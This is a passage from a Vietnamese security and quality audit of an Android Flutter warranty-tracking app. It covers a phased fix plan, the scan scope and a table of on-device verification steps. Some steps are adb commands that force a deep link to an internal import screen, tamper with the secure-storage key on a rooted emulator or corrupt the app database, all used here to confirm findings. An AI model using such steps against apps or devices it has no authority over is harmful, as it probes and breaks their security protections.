| LOCK-01, LOCK-02, LOCK-03, LOCK-04 | Không | LOCK-01 sửa trong `onLifecycle`: test kỹ các ca bật/tắt lock, timeout 0 và >0. LOCK-04 tắt deep link Flutter: kiểm lại luồng notification (đi qua `openLink`, không qua deep link nên không ảnh hưởng). |
| SET-01, REM-03, SET-04 (các nhánh "DB lỗi") | Nên làm cùng nhau: cùng điều kiện `openFailure`/`dbFailure` | Thấp; khó tái hiện — viết widget test với provider override. |

### Giai đoạn 2 — Độ đúng của nhắc nhở & crash (≈ 3–4 ngày)
| Việc | Phụ thuộc | Rủi ro regression |
|---|---|---|
| REM-01 (so sánh `millisecondsSinceEpoch`) + test đi qua `DriftReminderStore` thật | Không | Thấp. |
| REM-02 (tập "còn liên quan" từ đầu ngày) | Nên xong trước REM-05, REM-07 vì cùng sửa `planNotifications`/`run()` | Trung bình: đụng ledger và rolling window 50. Bắt buộc test máy thật (notification đã hiện phải còn; DONE/DISMISSED vẫn bị gỡ). |
| REM-04 | **Cần quyết định** câu chữ §5.2.8 | Thấp. |
| REM-07 | **Cần quyết định**: chặn ở form hay "bắn bù" (dùng `lastNotifiedOn`) | Trung bình nếu chọn bắn bù: dễ sinh notification trùng — cần REM-05 trước. |
| REM-05, REM-06, REM-08 | REM-05 sau REM-02 | Thấp. |
| ATT-02 (raster PDF theo trang) | Không | Trung bình: viewer PDF đổi luồng dữ liệu; test PDF 1 trang, 100+ trang, PDF hỏng. |

### Giai đoạn 3 — Bug tính năng (≈ 3–4 ngày)
| Việc | Phụ thuộc | Rủi ro regression |
|---|---|---|
| RPT-01 font fallback cho PDF | **Cần quyết định**: nhúng Noto theo script (tăng dung lượng APK, có thể tải theo yêu cầu) hay tối thiểu đổi ký hiệu tiền sang mã ISO | PDF golden (`integration_test/insurance_report_golden_test.dart`) sẽ đổi; cập nhật baseline. |
| RPT-02, RPT-04, RPT-05, ATT-03, ATT-04, ATT-07, ATT-10, ATT-11, APP-01, SET-02, SET-03, HH-01, CSV-03, CSV-04, SUP-01, PAY-01 | Độc lập | Thấp; mỗi mục S. RPT-04 đổi thứ tự thẻ tổng → cập nhật UI golden. |
| PAY-02 | **Cần quyết định** chính sách grace khi SDK trả dữ liệu cache | Trung bình: liên quan quyền Premium của người đã trả tiền; test với sandbox RevenueCat. |

### Giai đoạn 4 — Hiệu năng (≈ 4–6 ngày)
| Việc | Phụ thuộc | Rủi ro regression |
|---|---|---|
| ATT-06 (`watchOne`, mapper không giải mã cho list, Settings dùng `summaryProvider`) | Nên làm trước ATT-08 | Trung bình: đổi cách các màn lấy dữ liệu; chạy lại `test/widget_test.dart` và fakes. |
| ATT-08 (LRU thumbnail + query ảnh đại diện gộp) | Sau ATT-06 | Thấp; nhớ xóa khỏi LRU khi attachment bị xóa. |
| BAK-04, BAK-05 (gom việc vào một worker) | Sau đợt "validate restore" để không xung đột | Trung bình: đụng định dạng/luồng backup; so byte-by-byte backup trước/sau. |
| CSV-01, ATT-13, ATT-14 | Độc lập | Thấp. |

### Giai đoạn 5 — Còn lại
CORE-03, CORE-04, CORE-05, ATT-09, ATT-12. Đều S, rủi ro thấp.

### Quyết định cần chủ sản phẩm chốt
1. Mức trần giá (ATT-05/CSV-05).
2. Câu chữ §5.2.8 về "Hoãn" với reminder chưa tới hạn (REM-04).
3. Reminder có giờ hẹn đã qua trong ngày: chặn hay bắn bù (REM-07).
4. Chiến lược font PDF cho chữ ngoài Latin (RPT-01).
5. Grace 3 ngày khi offline (PAY-02).

## 5. Phạm vi

### Đã quét
- `lib/` toàn bộ code tự viết (316 file, ~37k dòng), chia 6 nhóm: core + bootstrap; backup + csv; items + attachments + scan; reminders + warranty + notifications; lock + paywall + entitlements + legal + support directory; app shell + settings + reports + onboarding + household + taxonomy + gallery.
- `android/`: `AndroidManifest.xml` (main/debug/profile), `res/xml/data_extraction_rules.xml`, `res/xml/network_security_config.xml`, `MainActivity.kt` (3 platform channel), `app/build.gradle.kts`, `build.gradle.kts`, `settings.gradle.kts`, `gradle.properties`, `proguard-rules.pro`, `permissions.allowlist`; merged manifest và `resources.txt` của bản `prodRelease` đã build sẵn; `resources.arsc` của APK prod.
- `pubspec.yaml`, `pubspec.lock` (phiên bản), `env/*.json` (chỉ tên khóa và tiền tố, không chép giá trị), `assets/` (grep tìm secret: không có), `.github/workflows/{ci,osv,update-goldens}.yml`.
- Mã nguồn plugin liên quan trong pub cache: `flutter_secure_storage` 11.2.0, `flutter_local_notifications` 23.0.4, `workmanager` 0.10.10, `printing` 5.15.1, `share_plus` 13.3.1, `image_picker_android`, `android_file_picker` 2.2.2, `archive` 4.7.1, `image` 4.13.1, `pdf` 3.13.1, `local_auth_android`, `google_mlkit_commons`, `csv` 8.0.0.

### Không quét (và lý do)
- **iOS**: repo chưa có thư mục `ios/`.
- **Backend**: không có. `web/IntroductionPage` là site tĩnh, để ngoài phạm vi theo thống nhất (phần app tải legal Markdown từ CDN thì đã quét).
- Code sinh tự động: `*.g.dart`, `*.freezed.dart`, `app_localizations*.dart`.
- `test/`, `tool/`: chỉ đọc khi cần kiểm chứng hoặc nhận xét thiếu test.
- `android/key.properties`, `local.properties`: cố ý không mở (gitignored); đã xác nhận keystore và `key.properties` chưa từng được commit.
- Tra CVE online cho dependency và OSV-Scanner: máy không có tool; CI đã có workflow OSV.
- `dart run tool/check_manifest.dart`: cần build release mới, bỏ qua theo thống nhất.

### File chỉ đọc một phần (rủi ro thấp, ghi để session sau tiếp tục nếu cần)
- items: `item_form_page.dart` (~60%: gate, init, scan, draft, save, PopScope), `item_detail_page.dart`, `item_detail_widgets.dart`, `item_card.dart`, `home_page.dart`, `home_filter_bar.dart`, `quick_add_sheet.dart`, `item_form_state.dart` (dò theo pattern).
- Chưa đọc: `home_overview.dart`, `home_header.dart`, `home_empty_state.dart`, `item_error_text.dart`, `attachment_labels.dart`, `camera_primer.dart`, `items/domain/item_query.dart`, `scan/domain/{receipt_names,receipt_tokens,receipt_locales,brand_catalog,parsed_receipt,form_merger,ocr_script}.dart`, `scan/application/ocr_usage_reporter.dart` (chỉ grep).
- backup: `backup_banner_controller.dart`, `drift_backup_reminder_source.dart`, `domain/backup_reminder.dart`, `backup_reminder_banner.dart`, `key_reset_banner.dart`, `backup_widgets.dart`, `csv_labels.dart` chưa đọc; `backup_wizard_page.dart`, `restore_wizard_page.dart`, `csv_import_page.dart` chỉ lướt (logic nằm ở controller đã đọc hết).
- reminders: `reminder_card.dart`, `warranty_ring.dart`, `offsets_sheet.dart`, `warranty/presentation/warranty_meter.dart` đọc một phần (UI vẽ thuần).
- app/theme: `phosphor_icons.dart`, `color_schemes.dart`, `spacing.dart`, `typography.dart`, `status_colors.dart`, `viewer_colors.dart` (hằng số); phần lớn `design_gallery.dart` (chỉ có ở flavor dev).
- core/widgets: `form_widgets.dart`, `app_sheet.dart`, `step_progress.dart` chỉ grep controller/dispose/listener/Timer.
- `docs/REVENUECAT_SETUP.md`, `lib/core/entitlements/feature_gate.dart` (bypass phía client là Low theo thiết kế).

### Cần kiểm chứng trên thiết bị thật
| Mục | Cách kiểm |
|---|---|
| CORE-01 | Cài bản `prod` release đã shrink, tạo reminder đến hạn sau 1 phút; `aapt2 dump resources` có `ic_stat_shield`. |
| CORE-02 | Emulator root, sửa `dek_v1` trong `shared_prefs/FlutterSecureStorage.xml`, mở app → phải ra `openFailure`, prefs không bị xóa; test nâng cấp từ bản cũ. |
| REM-02 | Đặt reminder trước 2 phút, đợi hiện, mở app → notification còn; nhánh Doze: `adb shell dumpsys deviceidle force-idle`. |
| REM-03 | Làm hỏng `db.sqlite` qua adb, mở app, `adb shell dumpsys alarm` vẫn còn alarm. |
| REM-06 | App ở nền, đổi múi giờ, resume, `adb shell dumpsys alarm \| grep smart_warranty`. |
| ATT-01 | `adb shell run-as com.xocami.smart_warranty.dev ls -R cache` sau khi chụp/chọn/share. |
| ATT-02 | Mở PDF 300 trang, theo dõi `adb shell dumpsys meminfo`, đóng viewer ngay. |
| ATT-07 | PNG 20000×20000 (~1 MB) qua luồng Scan. |
| ATT-10 | Chặn vĩnh viễn quyền camera, thêm ảnh từ dải đính kèm. |
| ATT-12 | Android 13+: copy serial, xem preview clipboard. |
| LOCK-01 | Prompt sinh trắc học/PIN khi tắt App Lock → Home → mở lại từ Recents sau thời gian timeout. |
| LOCK-04 | `adb shell am start -n com.xocami.smart_warranty.dev/com.xocami.smart_warranty.MainActivity -d "x://h/settings/csv-import"`. |
| PAY-01, PAY-02 | Sandbox RevenueCat: mua lại sản phẩm đã sở hữu; offline >3 ngày qua kỳ gia hạn. |
| RPT-01 | Xuất PDF với tên đồ tiếng Nhật/Nga và giá KRW. Ngoài ra PDF golden (`integration_test/insurance_report_golden_test.dart`) cần thiết bị vì `printing` rasterise native. |
| UI golden | `flutter test --tags golden` chỉ so trên Linux (CI); đã bị skip khi chạy trên Windows. |
| Bật/tắt Dynamic color, onboarding màn ngang chữ 2x | Chưa kiểm; test hiện chỉ phủ màn dọc 360×800. |
